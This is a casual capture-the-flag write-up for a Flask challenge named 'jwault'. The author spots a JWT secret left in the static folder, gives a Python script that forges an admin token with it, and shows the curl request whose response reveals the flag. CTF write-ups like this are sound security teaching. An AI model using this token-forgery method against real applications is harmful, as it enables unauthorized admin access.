# jwault

a flask app. nice.

![alt text](image.png)

pretty cool

# burger king foot lettuce

so there's a few things going on here

![alt text](image-1.png)

![alt text](image-2.png)

so basically

![alt text](image-3.png)

goal is to open the vault

need to satisfy these conditions

![alt text](image-4.png)


since the challenge is named jwault it should be something about jwt token auth maybe

uhhh probably take admin's jwt auth token lets see what this other code is doing

![alt text](image-5.png)

ooooo thats not a good idea, static is where assets live

given my knowledge of web design (professional A grade) thats where your high quality content like css goes 

so we're placing jwt auth tokens in static folder now. nice.

most interesting part is leaving the jwt secret out in the open

![alt text](image-6.png)

so lets just get that real quick

![alt text](image-7.png)

another thing is the vault.schedule

![alt text](image-8.png)

given these 2 we should be able to try complete both conditions

nice, lets go make that jwt auth token

```py

import jwt
import time

secret = "679701384e6fbf43dd21db0c21d3a183866af139417de85255a7ec46ba012afd"
opens_at = 1797159840

payload = {
    "sub": "admin",
    "iat": int(time.time()),
    "exp": opens_at + 10000,  # past opes at
}

token = jwt.encode(payload, secret, algorithm="HS256")
print(token)

```

and curling this we should get this

```
[shaurya@omen-arch jwault]$ curl --cookie "token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsImlhdCI6MTc5NjU4NTYwNCwiZXhwIjoxNzk3MTY5ODQwfQ.ImQGYqufhrFxQdJf_nm5OuI_4c7W7ICI2YBJ3kih-n8" http://localhost:3000/vault
<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Vault - JWault</title>
  <link rel="icon" href="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 32 32'%3E%3Crect width='32' height='32'/%3E%3Ctext x='16' y='23' font-family='Arial' font-size='18' font-weight='700' fill='white' text-anchor='middle'%3EJW%3C/text%3E%3C/svg%3E">
  <link rel="stylesheet" href="/static/main.css">
</head>
<body>
  <main class="page">
    <header class="top">
      <a class="wordmark" href="/">JWault</a>
      <nav><a href="/logout">Sign out</a></nav>
    </header>

    

  
  


<h1 class="state"><span>Vault status:</span> Open</h1>

<dl class="rows">
  <dt>User</dt><dd>admin</dd>
  <dt>Access</dt><dd>Admin</dd>
  <dt>Eligibility</dt><dd class="eligible">Eligible</dd>
  <dt>Vault opens</dt><dd><time datetime="2026-12-13T16:34:00+05:30">2026-12-13 16:34 IST</time></dd>
</dl>


<code class="code">nite{open_sesame}</code>


  </main>
</body>
```